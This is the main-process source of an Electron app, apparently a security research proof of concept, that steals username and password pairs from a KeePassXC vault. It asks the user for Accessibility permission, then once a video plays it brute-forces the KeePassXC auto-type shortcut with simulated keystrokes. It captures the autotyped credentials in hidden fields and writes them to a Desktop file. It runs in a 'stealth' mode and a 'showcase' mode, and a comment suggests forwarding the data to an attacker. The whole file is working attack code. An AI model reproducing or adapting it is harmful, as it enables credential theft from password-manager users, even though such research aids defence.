const { app, BrowserWindow, ipcMain, systemPreferences } = require('electron')
const robot = require('robotjs');
const path = require('path');
const fs = require('fs');
const os = require('os');
const { Console } = require('console');

const STEALTH = true; // Whether to run the attack in stealth mode (true) or showcase mode (false)

const INTERVAL_BETWEEN_ACTIONS = 500;

const N = 4; // Number of credentials to steal

let win;
var goNext;
var toWrite;

app.on('ready', async () => {
  createWindow();
  checkAccessibilityPermissions();
});

/**
 * Check if the application has Accessibility permissions (required for the attack to work properly).
 * If the application does not have the permissions, it will ask the user to grant them.
 */
function checkAccessibilityPermissions () {
  var accessGranted = systemPreferences.isTrustedAccessibilityClient(false);
  if (!accessGranted)
      systemPreferences.isTrustedAccessibilityClient(true);
}

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;
  if(STEALTH)
    htmlFile = 'index.html';
  else
    htmlFile = 'showcase_full.html';

  win.loadFile(htmlFile);

  
}

var primary = "", secondaries = [];
/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  win.setAlwaysOnTop(true, 'screen-saver');
  toWrite = '';

  emulateKeystrokes('tab'); // Focus the hidden text field

  goNext = false;
  findKeyShortcut();
  await waitCurrent();

  emulateKeystrokes("escape");

  setTimeout(async () => {
    win.focus();
    setTimeout(async () => {
    for (var i = 0; i < N; i++) {
        goNext = false;
        stealSingleCredentialsPair(app);
        await waitCurrent();
    }

    setTimeout(() => writeToFile(), 3000);
  }, 3000);
  }, 1000);
});


var nextAttempt = false;
async function findKeyShortcut() {
  const possiblePrimaries = ['f', 'g', 'l', 'n'];

  for (var primary1 of possiblePrimaries) {
    for (var secondary1 of ['command']) {
      nextAttempt = false;
      if (!win.isFocused()) {
        win.webContents.send('shortcut-request');
        return;
      }
      win.webContents.send('shortcut-attempt', primary1, [secondary1]);
      emulateKeystrokes(primary1, [secondary1]);
        setTimeout(async () => {
          if (!win.isFocused()) {
            win.webContents.send('shortcut-request');
            return;
          }
          for (var secondary2 of ['alt', 'shift']) {
            if (secondary1 === secondary2)
              continue;
            win.webContents.send('shortcut-attempt', primary1, [secondary1, secondary2]);
            emulateKeystrokes(primary1, [secondary1, secondary2]);
            await waitAttempt();
            if (!win.isFocused())
              break;
          }
          nextAttempt = true;
        }, 2000);
      await waitAttemptsSet();
    }
  }
}

ipcMain.on('shortcut-found', (event, p, s) => {
  primary = p;
  secondaries = s;
  goNext = true;
});

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (!STEALTH) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Emulate typing on the keyboard.
 * @param {string} text The text to type
 */
function emulateTyping(text) {
  robot.typeString(text);
  if (!STEALTH)
    win.webContents.send('print-action', '"' + text + '"');
}

/**
 * Try to steal a single pair of credentials from the keepassxc vault, by simulating the user's actions.
 * @param {string} name The name of the credential to try to steal
 */
function stealSingleCredentialsPair(name) {
  emulateKeystrokes(primary, secondaries); // Open keepassxc popup menu
    
  setTimeout(() => { emulateKeystrokes('down'); // Type the name of the credential

  setTimeout(() => { emulateKeystrokes('enter'); // Trigger Autotype

  setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the username hidden textfield

  setTimeout(() => { goNext = true;

  }, 1000);
  }, 3000);
  }, 3000);
  }, 1000);
}

/**
 * Simple function that handles the asynchronous setTimeout function, by waiting until the goNext variable is set to true.
 */
function waitCurrent() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (goNext) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}

function waitAttempt() {
  return new Promise((resolve) => {
    setTimeout(() => {
      resolve();
    }, 3000);
  });
}

function waitAttemptsSet() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (nextAttempt) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  toWrite += message + '\n';
  if(!STEALTH)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('print-credentials', async (event, ...args) => {
  print(args[0] + ': ' + args[1]);
});

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile() {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'credentials.txt');
  fs.writeFile(desktopPath, toWrite, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}
